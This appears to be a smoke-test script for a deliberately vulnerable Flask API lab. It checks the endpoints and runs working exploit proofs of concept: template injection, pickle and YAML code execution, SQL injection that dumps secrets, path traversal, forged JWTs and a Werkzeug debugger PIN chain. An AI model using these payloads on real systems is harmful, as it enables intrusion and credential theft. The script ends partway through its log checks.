#!/usr/bin/env bash
#
# Smoke test for the internal services API.
#
# Builds the Ubuntu 20.04 test image, starts PostgreSQL 12 (seeded from
# build/sample/portal_seed.sql), Redis and the service on a private Docker
# network, checks every endpoint and exercises each documented proof of concept
# from VULNERABILITIES.md. Containers and the network are removed on exit.
#
#   ./smoke.sh            run everything, clean up
#   KEEP=1 ./smoke.sh     leave the stack running afterwards for manual testing
#
# Needs: docker, curl, bash. Everything else runs inside the containers.
# Host ports (bound to 127.0.0.1 only): 18083 api, 18433 postgres, 18379 redis.
#
# The service is deliberately vulnerable. Do not publish these ports on a real
# network interface.

set -uo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
APP_DIR="$(dirname "$HERE")"
REPO="$(cd "$APP_DIR/../.." && pwd)"
SEED="${BW_SEED_SQL:-$REPO/build/sample/portal_seed.sql}"
SITE="${BW_SITE_JSON:-$REPO/build/sample/site.json}"

IMAGE="bwtest-api:focal"
PG_IMAGE="${PG_IMAGE:-postgres:12-alpine}"
REDIS_IMAGE="${REDIS_IMAGE:-redis:5-alpine}"
NET="bwtest-api-net"
PG="bwtest-api-pg"
REDIS="bwtest-api-redis"
APP="bwtest-api-app"
ATTACKER="bwtest-api-attacker"
API="http://127.0.0.1:18083"

TMP="$(mktemp -d "${TMPDIR:-/tmp}/bwtest-api.XXXXXX")"
OUT="$TMP/body"
HDR="$TMP/headers"
PASS=0
FAIL=0
FAILED=""

cleanup() {
  if [ "${KEEP:-0}" = "1" ]; then
    echo
    echo "KEEP=1: stack left running. API at $API"
    echo "  remove with: docker rm -f $APP $PG $REDIS; docker network rm $NET"
  else
    docker rm -f "$APP" "$PG" "$REDIS" "$ATTACKER" >/dev/null 2>&1
    docker network rm "$NET" >/dev/null 2>&1
  fi
  rm -rf "$TMP"
}
trap cleanup EXIT

section() { printf '\n== %s\n' "$1"; }
pass()    { PASS=$((PASS + 1)); printf '  [PASS] %s\n' "$1"; }
fail() {
  FAIL=$((FAIL + 1))
  FAILED="$FAILED\n  - $1"
  printf '  [FAIL] %s\n' "$1"
  [ -n "${2:-}" ] && printf '         %s\n' "$2"
  if [ -s "$OUT" ]; then printf '         body: %s\n' "$(head -c 400 "$OUT" | tr '\n' ' ')"; fi
}
die() { echo "FATAL: $1" >&2; exit 2; }

# req METHOD PATH [curl args...]  ->  $CODE, body in $OUT, headers in $HDR
req() {
  local method="$1" path="$2"
  shift 2
  : > "$OUT"
  CODE=$(curl -sS -m 60 -o "$OUT" -D "$HDR" -w '%{http_code}' -X "$method" "$@" "$API$path" 2>"$TMP/curl.err") || CODE="000"
}
has()   { grep -aqF -- "$1" "$OUT"; }
hasre() { grep -aqE -- "$1" "$OUT"; }
# expect "description" HTTP_CODE [needle...]   every needle must appear in the body
expect() {
  local desc="$1" want="$2" why="" needle
  shift 2
  [ "$CODE" = "$want" ] || why="HTTP $CODE, wanted $want"
  for needle in "$@"; do
    has "$needle" || why="${why:+$why; }missing '$needle'"
  done
  if [ -z "$why" ]; then pass "$desc"; else fail "$desc" "$why"; fi
}
# python inside the service container (Python 3.8, same libraries as the service)
py()   { docker exec -i -w /opt/internal-api "$APP" python3 "$@"; }
# jget 'python expression over d'  ->  value from the JSON body of the last request
jget() { py -c "import json,sys; d=json.load(sys.stdin); print($1)" < "$OUT" 2>/dev/null; }

[ -f "$SEED" ] || die "seed SQL not found: $SEED"
[ -f "$SITE" ] || die "site JSON not found: $SITE"
command -v docker >/dev/null || die "docker is required"
command -v curl >/dev/null || die "curl is required"

# --------------------------------------------------------------------------
section "Build and start"
# --------------------------------------------------------------------------
docker rm -f "$APP" "$PG" "$REDIS" "$ATTACKER" >/dev/null 2>&1
docker network rm "$NET" >/dev/null 2>&1

docker build -q -t "$IMAGE" -f "$HERE/Dockerfile" "$APP_DIR" >/dev/null || die "image build failed"
echo "  image $IMAGE built"
docker run --rm --entrypoint python3 "$IMAGE" -c '
import platform, flask, werkzeug, jinja2, psycopg2, redis, ldap3, yaml, jwt, requests
print("  python %s | flask %s | werkzeug %s | jinja2 %s | psycopg2 %s | redis %s | ldap3 %s | pyyaml %s | pyjwt %s | requests %s" % (
    platform.python_version(), flask.__version__, werkzeug.__version__, jinja2.__version__,
    psycopg2.__version__.split()[0], redis.__version__, ldap3.__version__, yaml.__version__, jwt.__version__,
    requests.__version__))'

# test configuration = shipped sample with container host names
docker run --rm -i --entrypoint python3 "$IMAGE" - > "$TMP/internal-api.json" <<EOF
import json
cfg = json.load(open("/opt/internal-api/config.sample.json"))
cfg["db"]["host"] = "$PG"
cfg["redis"]["host"] = "$REDIS"
cfg["ldap"]["host"] = "127.0.0.1"
cfg["ldap"]["timeout"] = 3
print(json.dumps(cfg, indent=2))
EOF
eval "$(docker run --rm -i --entrypoint python3 "$IMAGE" -c '
import json, shlex, sys
cfg = json.load(sys.stdin)
for name, value in (("DB_NAME", cfg["db"]["name"]), ("DB_USER", cfg["db"]["user"]), ("DB_PASS", cfg["db"]["password"]),
                    ("API_KEY", cfg["api_key"]), ("JWT_SECRET", cfg["jwt_secret"]),
                    ("LDAP_PASS", cfg["ldap"]["bind_password"])):
    print("%s=%s" % (name, shlex.quote(str(value))))' < "$TMP/internal-api.json")"
[ -n "${DB_PASS:-}" ] || die "could not read the test configuration"

docker network create "$NET" >/dev/null || die "cannot create network"
docker run -d --name "$PG" --network "$NET" -p 127.0.0.1:18433:5432 \
  -e POSTGRES_PASSWORD=bwtest-postgres "$PG_IMAGE" >/dev/null || die "cannot start postgres"
docker run -d --name "$REDIS" --network "$NET" -p 127.0.0.1:18379:6379 "$REDIS_IMAGE" >/dev/null || die "cannot start redis"

for _ in $(seq 1 60); do
  docker exec "$PG" psql -U postgres -h 127.0.0.1 -tAc 'select 1' >/dev/null 2>&1 && break
  sleep 1
done
docker exec "$PG" psql -U postgres -h 127.0.0.1 -tAc 'show server_version' | sed 's/^/  postgres /'

docker exec -i "$PG" psql -q -U postgres -v ON_ERROR_STOP=1 -v usr="$DB_USER" -v pw="$DB_PASS" -v db="$DB_NAME" <<'EOF' || die "cannot create database role"
CREATE ROLE :"usr" LOGIN PASSWORD :'pw';
CREATE DATABASE :"db" OWNER :"usr";
EOF
docker cp "$SEED" "$PG:/tmp/portal_seed.sql" >/dev/null
docker exec -e PGPASSWORD="$DB_PASS" "$PG" psql -q -v ON_ERROR_STOP=1 -h 127.0.0.1 -U "$DB_USER" -d "$DB_NAME" \
  -f /tmp/portal_seed.sql >/dev/null || die "seed load failed"
pgq() { docker exec -e PGPASSWORD="$DB_PASS" "$PG" psql -h 127.0.0.1 -U "$DB_USER" -d "$DB_NAME" -tAc "$1"; }
echo "  database seeded: $(pgq 'select count(*) from customers') customers, $(pgq 'select count(*) from invoices') invoices"
docker exec "$REDIS" redis-cli info server | grep -a redis_version | tr -d '\r' | sed 's/^/  /'

docker create --name "$APP" --network "$NET" -p 127.0.0.1:18083:8000 "$IMAGE" >/dev/null || die "cannot create service container"
docker cp "$TMP/internal-api.json" "$APP:/etc/battleworld/internal-api.json" >/dev/null
docker cp "$SITE" "$APP:/etc/battleworld/site.json" >/dev/null
docker start "$APP" >/dev/null || die "cannot start service"
for _ in $(seq 1 40); do
  [ "$(curl -s -o /dev/null -m 3 -w '%{http_code}' "$API/health")" = "200" ] && break
  sleep 1
done
[ "$(curl -s -o /dev/null -m 3 -w '%{http_code}' "$API/health")" = "200" ] || {
  docker logs "$APP" 2>&1 | tail -30
  die "service did not become healthy"
}
echo "  service up at $API (process: $(docker exec "$APP" sh -c 'tr "\0" " " < /proc/1/cmdline'), user $(docker exec "$APP" id -un))"

# --------------------------------------------------------------------------
section "Service endpoints"
# --------------------------------------------------------------------------
req GET /health
expect "GET /health reports database and redis ok" 200 '"status": "ok"' '"database": "ok"' '"redis": "ok"'

req GET /version -H 'X-Request-ID: bwtest-rid-0001'
expect "GET /version returns service, build, python, flask, hostname" 200 \
  '"service": "internal-api"' '"build"' '"python": "3.8' '"flask": "1.1.1"' '"hostname"'
if grep -aqi '^x-request-id: bwtest-rid-0001' "$HDR"; then pass "X-Request-ID is echoed on the response"
else fail "X-Request-ID is echoed on the response"; fi

req GET /docs
expect "GET /docs is a self-contained HTML page listing the API" 200 \
  '<!doctype html>' '/api/billing/statement' '/api/reports/run' '/api/staff/lookup' '/api/debug/env'
if grep -aqiE '(src|href)="https?://' "$OUT"; then fail "GET /docs has no external assets"; else pass "GET /docs has no external assets"; fi

req GET /openapi.json
expect "GET /openapi.json is an OpenAPI 3 document" 200 '"openapi": "3.0.3"'
N_PATHS=$(jget 'len(d["paths"])')
if [ "${N_PATHS:-0}" -ge 15 ]; then pass "openapi.json describes $N_PATHS paths"; else fail "openapi.json describes all paths" "got ${N_PATHS:-none}"; fi

req GET /nope
expect "unknown path returns a JSON 404" 404 '"error": "not found"'

# --------------------------------------------------------------------------
section "Customers and invoices (A01: no credentials sent anywhere below)"
# --------------------------------------------------------------------------
req GET /api/customers
expect "GET /api/customers returns the first page" 200 '"items"' '"customer_no"'
CID=$(jget 'd["items"][0]["id"]')
CNAME=$(jget 'd["items"][0]["display_name"]')
CLAST=$(jget 'd["items"][0]["display_name"].split()[-1]')
COUNT=$(jget 'd["count"]')
[ "$COUNT" = "25" ] && pass "default page size is 25" || fail "default page size is 25" "count=$COUNT"
LABEL=$(jget 'd["labels"]["customer"]')
WANT_LABEL=$(py -c 'import json; print(json.load(open("/etc/battleworld/site.json"))["profile"]["portal"]["customer"]["singular"])')
[ -n "$LABEL" ] && [ "$LABEL" = "$WANT_LABEL" ] && pass "labels come from the industry profile (customer = $LABEL)" \
  || fail "labels come from the industry profile" "got '$LABEL', profile says '$WANT_LABEL'"

req GET /api/customers -G --data-urlencode "q=$CLAST" --data-urlencode "per_page=5"
expect "GET /api/customers?q= searches by name" 200 "$CLAST"
req GET "/api/customers?page=2&per_page=5"
[ "$CODE" = "200" ] && [ "$(jget 'd["page"]')" = "2" ] && [ "$(jget 'd["count"]')" = "5" ] \
  && pass "GET /api/customers paging works" || fail "GET /api/customers paging works"

req GET "/api/customers/$CID"
expect "GET /api/customers/<id> returns the full record" 200 "$CNAME" '"tax_id"' '"payment_methods"' '"records"' '"extra"'
req GET /api/customers/99999999
expect "GET /api/customers/<id> returns 404 for an unknown id" 404 'not found'

req GET "/api/customers/$CID/invoices"
expect "GET /api/customers/<id>/invoices lists invoices with items and totals" 200 '"invoices"' '"invoice_no"' '"items"' '"balance_due"'
INV_ID=$(jget 'd["invoices"][0]["id"]')
INV_NO=$(jget 'd["invoices"][0]["invoice_no"]')
req GET "/api/invoices/$INV_ID"
expect "GET /api/invoices/<id> returns the invoice with items and customer" 200 "$INV_NO" '"items"' '"customer"'
req GET "/api/invoices/$INV_NO"
expect "GET /api/invoices/<invoice_no> works by number too" 200 "\"id\": $INV_ID"

OUTCOME=$(docker exec -e REQUIRE_KEY=1 -w /opt/internal-api "$APP" python3 -c '
import app
c = app.app.test_client()
print(c.get("/api/customers?per_page=1").status_code,
      c.get("/api/customers?per_page=1", headers={"X-API-Key": app.CONFIG["api_key"]}).status_code,
      c.get("/health").status_code)' 2>/dev/null)
[ "$OUTCOME" = "401 200 200" ] && pass "A01 the X-API-Key check exists and only applies with REQUIRE_KEY=1 (401/200/200)" \
  || fail "A01 the X-API-Key check exists and only applies with REQUIRE_KEY=1" "got '$OUTCOME'"
req GET "/api/customers/$CID" -H 'X-API-Key: wrong-key'
expect "A01 data endpoints answer without or with a wrong key in the shipped configuration" 200 '"tax_id"'

# --------------------------------------------------------------------------
section "Billing statement"
# --------------------------------------------------------------------------
COMPANY=$(py -c 'import json; print(json.load(open("/etc/battleworld/site.json"))["company"]["legal_name"])')
req POST /api/billing/statement -H 'Content-Type: application/json' -d "{\"customer_id\": $CID}"
expect "POST /api/billing/statement renders the default HTML statement" 200 '<!doctype html>' "$CNAME" "$COMPANY" 'Balance due'
grep -aqi '^content-type: text/html' "$HDR" && pass "statement is served as text/html" || fail "statement is served as text/html"
req POST /api/billing/statement -H 'Content-Type: application/json' \
  -d "{\"customer_id\": $CID, \"template\": \"<p>{{ customer.display_name }} owes {{ totals.balance_due }}</p>\"}"
expect "statement accepts a caller supplied template" 200 "<p>$CNAME owes"
req POST /api/billing/statement -H 'Content-Type: application/json' -d '{"customer_id": 99999999}'
expect "statement returns 404 for an unknown customer" 404 'not found'

cat > "$TMP/req.json" <<EOF
{"customer_id": $CID, "template": "{{ 7*7 }}|{{ config['JWT_SECRET'] }}|{{ config['DB']['password'] }}|{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}"}
EOF
req POST /api/billing/statement -H 'Content-Type: application/json' --data-binary @"$TMP/req.json"
expect "A02 SSTI: expression evaluated, secrets read from config, command executed as svcapi" 200 "49|$JWT_SECRET|$DB_PASS|uid=" '(svcapi)'

cat > "$TMP/req.json" <<EOF
{"customer_id": $CID, "template": "{{ lipsum.__globals__['__builtins__']['__import__']('os').popen('id; touch /tmp/bwtest-a02').read() }}"}
EOF
req POST /api/billing/statement -H 'Content-Type: application/json' --data-binary @"$TMP/req.json"
expect "A02 SSTI: second gadget (lipsum -> __builtins__ -> __import__)" 200 'uid=' '(svcapi)'
docker exec "$APP" test -f /tmp/bwtest-a02 && pass "A02 SSTI: marker file written on the host" \
  || fail "A02 SSTI: marker file written on the host"

cat > "$TMP/req.json" <<EOF
{"customer_id": $CID, "template": "{{ ''.__class__.__mro__[1].__subclasses__()|length }}"}
EOF
req POST /api/billing/statement -H 'Content-Type: application/json' --data-binary @"$TMP/req.json"
[ "$CODE" = "200" ] && hasre '^[0-9]{3,}$' && pass "A02 SSTI: object graph reachable (__subclasses__)" \
  || fail "A02 SSTI: object graph reachable (__subclasses__)"

# --------------------------------------------------------------------------
section "Staff directory"
# --------------------------------------------------------------------------
req GET /api/staff/lookup
expect "GET /api/staff/lookup requires a name" 400 'name is required'
SECONDS=0
req GET "/api/staff/lookup?name=smith"
expect "GET /api/staff/lookup degrades with a JSON error when the directory is unreachable" 503 \
  '"error": "directory unavailable"' '"detail"' '(cn=*smith*)'
[ "$SECONDS" -le 10 ] && pass "directory failure returns quickly (${SECONDS}s)" || fail "directory failure returns quickly" "${SECONDS}s"
req GET /api/staff/lookup -G --data-urlencode 'name=zz*)(servicePrincipalName=*'
expect "A07 LDAP injection: metacharacters reach the filter unescaped" 503 \
  '(|(cn=zz*)(servicePrincipalName=*)(sAMAccountName=zz*)(servicePrincipalName=*)(mail=zz*)(servicePrincipalName=*))'
if py - < "$HERE/ldap_mock_check.py"; then pass "A07 LDAP injection verified against the in-memory directory"
else fail "A07 LDAP injection verified against the in-memory directory"; fi
: > "$OUT"

# --------------------------------------------------------------------------
section "Reports"
# --------------------------------------------------------------------------
req POST /api/reports/run -H 'Content-Type: application/json' -d '{"report": "nope"}'
expect "unknown report is rejected with the list of reports" 400 'ageing_invoices' 'new_customers_by_month' 'top_balances'

for REPORT in ageing_invoices new_customers_by_month top_balances; do
  req POST /api/reports/run -H 'Content-Type: application/json' -d "{\"report\": \"$REPORT\"}"
  ROWS=$(jget 'd["row_count"]')
  if [ "$CODE" = "200" ] && [ "${ROWS:-0}" -gt 0 ] && has '"cache": "miss"'; then pass "report $REPORT runs ($ROWS rows)"
  else fail "report $REPORT runs" "HTTP $CODE rows=${ROWS:-none}"; fi
done
KEY=$(jget 'd["cache_key"]')
FILE=$(jget 'd["file"]')
[ "$KEY" = "bwapi:report:top_balances:99914b932bd37a50b983c5e7c90ae93b" ] \
  && pass "report cache key is predictable ($KEY)" || fail "report cache key is predictable" "got $KEY"
[ "$(docker exec "$REDIS" redis-cli exists "$KEY" | tr -d '\r')" = "1" ] \
  && pass "report result is stored in redis" || fail "report result is stored in redis"
req POST /api/reports/run -H 'Content-Type: application/json' -d '{"report": "top_balances"}'
expect "second run is served from the redis cache" 200 '"cache": "hit"'

PARAMS=$(py -c 'import base64, datetime, pickle; print(base64.b64encode(pickle.dumps({"limit": 3, "min_balance": 100}, 2)).decode())')
req POST /api/reports/run -H 'Content-Type: application/json' -d "{\"report\": \"top_balances\", \"params\": \"$PARAMS\"}"
[ "$CODE" = "200" ] && [ "$(jget 'd["row_count"]')" = "3" ] && pass "pickled params from the portal are honoured (limit 3)" \
  || fail "pickled params from the portal are honoured (limit 3)"
PARAMS=$(py -c 'import base64, datetime, pickle; print(base64.b64encode(pickle.dumps({"as_of": datetime.date.today(), "months": 6}, 2)).decode())')
req POST /api/reports/run -H 'Content-Type: application/json' -d "{\"report\": \"new_customers_by_month\", \"params\": \"$PARAMS\"}"
[ "$CODE" = "200" ] && [ "$(jget 'len(d["rows"]) <= 6')" = "True" ] && pass "pickled params may carry date objects" \
  || fail "pickled params may carry date objects"

PAYLOAD=$(py - <<'EOF'
import base64, pickle, subprocess
class Run(object):
    def __reduce__(self):
        return (subprocess.check_output, (["sh", "-c", "id; touch /tmp/bwtest-a03"],))
print(base64.b64encode(pickle.dumps(Run(), 2)).decode())
EOF
)
req POST /api/reports/run -H 'Content-Type: application/json' -d "{\"report\": \"top_balances\", \"params\": \"$PAYLOAD\"}"
expect "A03 pickle deserialisation: command output returned in the error" 400 'uid=' '(svcapi)'
docker exec "$APP" test -f /tmp/bwtest-a03 && pass "A03 pickle deserialisation: marker file written on the host" \
  || fail "A03 pickle deserialisation: marker file written on the host"

py - <<'EOF' | docker exec -i "$REDIS" redis-cli -x SET "bwapi:report:top_balances:99914b932bd37a50b983c5e7c90ae93b" >/dev/null
import pickle, sys
class Poison(object):
    def __reduce__(self):
        return (eval, ("{'report': 'top_balances', 'rows': [], 'whoami': __import__('os').popen('id; touch /tmp/bwtest-a03-cache').read()}",))
sys.stdout.buffer.write(pickle.dumps(Poison(), 2))
EOF
req POST /api/reports/run -H 'Content-Type: application/json' -d '{"report": "top_balances"}'
expect "A03 second vector: poisoned redis cache entry executes on the next report run" 200 '"whoami": "uid=' '"cache": "hit"'
docker exec "$REDIS" redis-cli del "bwapi:report:top_balances:99914b932bd37a50b983c5e7c90ae93b" >/dev/null

# --------------------------------------------------------------------------
section "Report files"
# --------------------------------------------------------------------------
req GET /api/files
expect "GET /api/files lists the reports directory" 200 "$FILE" 'ageing_invoices_' 'new_customers_by_month_'
req GET "/api/files?path=$FILE"
expect "GET /api/files?path= returns a generated CSV" 200 'customer_id,customer_no,display_name'
req GET "/api/files?path=missing.csv"
expect "missing file returns a JSON 404" 404 'cannot read file'

req GET "/api/files?path=../../../../etc/passwd"
expect "A06 path traversal: ../ reaches /etc/passwd" 200 'root:x:0:0' 'svcapi'
req GET "/api/files?path=/etc/battleworld/internal-api.json"
expect "A06 path traversal: absolute path reads the service configuration" 200 "$DB_PASS" "$LDAP_PASS"
req GET "/api/files?path=/proc/self/environ"
expect "A06 path traversal: /proc/self/environ" 200 'BW_API_CONFIG=/etc/battleworld/internal-api.json'
req GET "/api/files?path=/opt/internal-api/app.py"
expect "A06 path traversal: service source code" 200 'Internal Services API' 'def billing_statement'
req GET "/api/files?path=/etc/battleworld"
expect "A06 path traversal: directory listing outside the reports directory" 200 '"name": "internal-api.json"'

# --------------------------------------------------------------------------
section "Customer import"
# --------------------------------------------------------------------------
cat > "$TMP/customers.yaml" <<'EOF'
- first_name: Dana
  last_name: Whitfield-Smoketest
  email: dana.whitfield@smoketest.example
  phone: (555) 010-0199
  city: Columbus
  state: OH
  dob: 1984-03-12
  tax_id: 900-12-3456
- company_name: Smoketest Supply Co
  email: ap@smoketest.example
  extra:
    source: bulk import
EOF
req POST "/api/import/customers?dry_run=1" -H 'Content-Type: text/yaml' --data-binary @"$TMP/customers.yaml"
expect "POST /api/import/customers?dry_run=1 validates without inserting" 200 '"dry_run": true' '"imported": 2'
[ "$(pgq "select count(*) from customers where email like '%@smoketest.example'")" = "0" ] \
  && pass "dry run wrote nothing" || fail "dry run wrote nothing"
req POST /api/import/customers -H 'Content-Type: text/yaml' --data-binary @"$TMP/customers.yaml"
expect "POST /api/import/customers loads YAML records" 201 '"imported": 2' '"failed": 0' 'Dana Whitfield-Smoketest'
req GET "/api/customers?q=Whitfield-Smoketest"
expect "imported customer is visible through the API" 200 'dana.whitfield@smoketest.example' '900-12-3456'
req POST /api/import/customers -H 'Content-Type: text/yaml' --data-binary 'just a string'
expect "non-list YAML is rejected" 400 'expected a list'

cat > "$TMP/evil.yaml" <<'EOF'
!!python/object/apply:subprocess.check_output
- ["sh", "-c", "id; touch /tmp/bwtest-a04"]
EOF
req POST /api/import/customers -H 'Content-Type: text/yaml' --data-binary @"$TMP/evil.yaml"
expect "A04 unsafe YAML: python/object/apply runs a command, output returned" 400 'uid=' '(svcapi)'
docker exec "$APP" test -f /tmp/bwtest-a04 && pass "A04 unsafe YAML: marker file written on the host" \
  || fail "A04 unsafe YAML: marker file written on the host"
req POST "/api/import/customers?dry_run=1" -H 'Content-Type: text/yaml' \
  --data-binary '!!python/object/apply:os.system ["touch /tmp/bwtest-a04-system"]'
docker exec "$APP" test -f /tmp/bwtest-a04-system && pass "A04 unsafe YAML: os.system one-liner works too" \
  || fail "A04 unsafe YAML: os.system one-liner works too"

# --------------------------------------------------------------------------
section "SQL injection (A05)"
# --------------------------------------------------------------------------
req GET /api/customers -G --data-urlencode "q=zzz' OR '1'='1' --" --data-urlencode "per_page=500"
ALL=$(jget 'd["count"]')
TOTAL=$(pgq 'select count(*) from customers')
[ "$CODE" = "200" ] && [ "$ALL" = "$TOTAL" ] && pass "A05 boolean: OR 1=1 returns every row and drops the LIMIT ($ALL rows)" \
  || fail "A05 boolean: OR 1=1 returns every row" "count=$ALL total=$TOTAL"

req GET /api/customers -G --data-urlencode \
  "q=zzz' UNION SELECT id, username, role, password_md5, email, api_key, reset_token, NULL, NULL, NULL FROM users--"
ADMIN_HASH=$(pgq "select password_md5 from users where username = 'admin'")
expect "A05 UNION: portal usernames, password hashes and API keys dumped from users" 200 '"customer_no": "admin"' "$ADMIN_HASH"

req GET /api/customers -G --data-urlencode \
  "q=zzz' UNION SELECT 0, key, value, NULL, NULL, NULL, NULL, NULL, NULL, NULL FROM settings--"
expect "A05 UNION: settings table (SMTP and LDAP secrets) dumped" 200 'ldap_bind_password' 'smtp_password' 'internal_api_key'

req GET /api/customers -G --data-urlencode "q=' AND 1=CAST((SELECT version()) AS int)--"
expect "A05 error based: database error text returned to the caller" 500 '"error": "database error"' 'PostgreSQL 12'

SECONDS=0
req GET /api/customers -G --data-urlencode "q='; SELECT pg_sleep(3)--"
[ "$SECONDS" -ge 3 ] && pass "A05 stacked query: pg_sleep(3) delayed the response (${SECONDS}s)" \
  || fail "A05 stacked query: pg_sleep(3) delayed the response" "${SECONDS}s, HTTP $CODE"

BEFORE=$(pgq "select value from settings where key = 'maintenance_mode'")
req GET /api/customers -G --data-urlencode "q='; UPDATE settings SET value = 'pwned' WHERE key = 'maintenance_mode'--"
AFTER=$(pgq "select value from settings where key = 'maintenance_mode'")
[ "$AFTER" = "pwned" ] && pass "A05 stacked query: UPDATE committed (maintenance_mode $BEFORE -> $AFTER)" \
  || fail "A05 stacked query: UPDATE committed" "value is '$AFTER'"
pgq "update settings set value = '$BEFORE' where key = 'maintenance_mode'" >/dev/null

# --------------------------------------------------------------------------
section "Secrets, tokens and admin (A08)"
# --------------------------------------------------------------------------
req GET /api/debug/env
expect "A08 GET /api/debug/env leaks environment and every configured secret" 200 \
  '"BW_API_CONFIG"' "$DB_PASS" "$LDAP_PASS" "$API_KEY" "\"jwt_secret\": \"$JWT_SECRET\""
expect "A07 the directory bind password is exposed by the debug endpoint" 200 "\"bind_password\": \"$LDAP_PASS\""

req GET /api/admin/config
expect "GET /api/admin/config without a token is refused" 401 'unauthorized'
req POST /api/tokens -H 'Content-Type: application/json' -d '{"service": "portal"}'
expect "POST /api/tokens issues a service token" 200 '"token"' '"role": "service"'
TOKEN=$(jget 'd["token"]')
req GET /api/admin/config -H "Authorization: Bearer $TOKEN"
expect "service token is not enough for /api/admin/config" 403 'admin role required'
req POST /api/tokens -H 'Content-Type: application/json' -d "{\"service\": \"ops\", \"api_key\": \"$API_KEY\"}"
ADMIN_TOKEN=$(jget 'd["token"]')
req GET /api/admin/config -H "Authorization: Bearer $ADMIN_TOKEN"
expect "admin token (issued with the API key) reads the running configuration" 200 "$DB_PASS" "$LDAP_PASS" '"requested_by": "ops"'

FORGED=$(py - <<'EOF'
import base64, hashlib, hmac, json
def b64(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()
claims = b64(json.dumps({"sub": "attacker", "role": "admin"}).encode())
none = b64(json.dumps({"alg": "none", "typ": "JWT"}).encode()) + "." + claims + "."
head = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
good = head + "." + claims + "." + b64(hmac.new(b"battleworld", (head + "." + claims).encode(), hashlib.sha256).digest())
bad = head + "." + claims + "." + b64(hmac.new(b"not-the-secret", (head + "." + claims).encode(), hashlib.sha256).digest())
print(none, good, bad)
EOF
)
set -- $FORGED
req GET /api/admin/config -H "Authorization: Bearer $1"
expect "A08 forged alg:none token is accepted as admin" 200 "$DB_PASS" "$LDAP_PASS" "$API_KEY" '"requested_by": "attacker"'
req GET /api/admin/config -H "Authorization: Bearer $2"
expect "A08 token signed with the weak shared secret is accepted as admin" 200 "$DB_PASS" '"requested_by": "attacker"'
req GET /api/admin/config -H "Authorization: Bearer $3"
expect "token signed with a wrong secret is refused" 401 'unauthorized'

CRACKED=$(py - "$TOKEN" <<'EOF'
import base64, hashlib, hmac, sys
head, body, sig = sys.argv[1].split(".")
for word in ("password", "secret", "changeme", "admin", "battleworld", "internal-api"):
    mac = base64.urlsafe_b64encode(hmac.new(word.encode(), (head + "." + body).encode(), hashlib.sha256).digest()).rstrip(b"=").decode()
    if mac == sig:
        print(word)
EOF
)
[ "$CRACKED" = "$JWT_SECRET" ] && pass "A08 signing secret recovered offline from an issued token with a six word list ($CRACKED)" \
  || fail "A08 signing secret recovered offline from an issued token" "got '$CRACKED'"

# --------------------------------------------------------------------------
section "Excessive data exposure (A10)"
# --------------------------------------------------------------------------
req GET "/api/customers/$CID"
PAN=$(jget 'd["payment_methods"][0]["card_number"]')
TAX=$(jget 'd["tax_id"]')
printf '%s' "$PAN" | grep -qE '^[0-9]{13,19}$' && pass "A10 full card number returned (${PAN:0:6}...${PAN: -4})" \
  || fail "A10 full card number returned" "got '$PAN'"
[ -n "$TAX" ] && [ "$TAX" != "None" ] && pass "A10 tax ID returned on the record" || fail "A10 tax ID returned on the record"
hasre '"exp": "[0-9]{2}/[0-9]{2}"' && pass "A10 card expiry returned" || fail "A10 card expiry returned"
req GET "/api/customers?per_page=3"
[ "$(jget 'all(i.get("tax_id") for i in d["items"])')" = "True" ] && pass "A10 tax IDs present in the list endpoint" \
  || fail "A10 tax IDs present in the list endpoint"
PORTAL_CID=$(pgq 'select customer_id from users where customer_id is not null order by id limit 1')
req GET "/api/customers/$PORTAL_CID"
hasre '"password_md5": "[0-9a-f]{32}"' && pass "A10 linked portal account returned with its password hash" \
  || fail "A10 linked portal account returned with its password hash"

# --------------------------------------------------------------------------
section "Debug mode (A09)"
# --------------------------------------------------------------------------
req GET /api/customers/abc
expect "A09 bad id raises an unhandled ValueError and the Werkzeug debugger page is served" 500 \
  'Werkzeug Debugger' 'ValueError' 'EVALEX = true' 'SECRET = "' '/opt/internal-api/app.py'
req GET "/api/customers?page=abc"
expect "A09 bad page parameter does the same" 500 'Werkzeug Debugger' 'ValueError'
req POST /api/billing/statement -H 'Content-Type: application/json' -d '{}'
expect "A09 missing customer_id raises a TypeError into the debugger" 500 'Werkzeug Debugger' 'TypeError'
req GET /console
expect "A09 interactive console is reachable and PIN protected" 200 'Interactive Console' 'EVALEX_TRUSTED = false'
SECRET=$(sed -n 's/.*SECRET = "\([^"]*\)".*/\1/p' "$OUT" | head -1)
req GET "/console?__debugger__=yes&cmd=1%2B1&frm=0&s=$SECRET"
[ "$CODE" = "404" ] && pass "console refuses commands before the PIN is entered" \
  || fail "console refuses commands before the PIN is entered" "HTTP $CODE"

# run from a second container on the network, i.e. a remote client with no access to the service host
docker run --rm -i --name "$ATTACKER" --network "$NET" --entrypoint python3 "$IMAGE" \
  - "http://$APP:8000" "__import__('os').popen('id; touch /tmp/bwtest-a09').read()" < "$HERE/pin_poc.py" > "$TMP/pin.out" 2>&1
sed 's/^/    /' "$TMP/pin.out"
grep -q 'uid=.*(svcapi)' "$TMP/pin.out" && docker exec "$APP" test -f /tmp/bwtest-a09 \
  && pass "A09 chain: PIN recomputed through the file read (A06), console unlocked, command executed" \
  || fail "A09 chain: PIN recomputed through the file read (A06), console unlocked, command executed"

# --------------------------------------------------------------------------
section "Access log"
# --------------------------------------------------------------------------
py - <<'EOF' > "$TMP/log.out" 2>&1
import json
required = ("timestamp", "request_id", "remote_addr", "method", "path", "query", "status", "duration_ms")
records = [json.loads(line) for line in open("/var/lib/internal-api/logs/api.log")]
checks = []
def check(name, ok):
    checks.append(ok)
    print("%s %s" % ("PASS" if ok else "FAIL", name))
check("api.log has one JSON object per request (%d lines)" % len(records), len(records) > 60)
check("every line carries %s" % ", ".join(required), all(all(k in r for k in required) for r in records))
check("caller supplied X-Request-ID is logged", any(r["request_id"] == "bwtest-rid-0001" and r["path"] == "/version" for r in records))
check("a request id is generated when none is sent", all(r["request_id"] for r in records))
check("status and duration are recorded", all(isinstance(r["status"], int) and r["status"] >= 200 and r["duration_ms"] >= 0 for r in records))
check("query strings are logged (SQL injection visible)", any("UNION" in r["query"] and r["path"] == "/api/customers" for r in records))
check("request bodies are logged (SSTI payload visible)", any(r["path"] == "/api/billing/statement" and "lipsum" in (r.get("body") or "") for r in records))
check("unhandled exceptions are logged with status 500", any(r["path"] == "/api/customers/abc" and r["status"] == 500 for r in records))
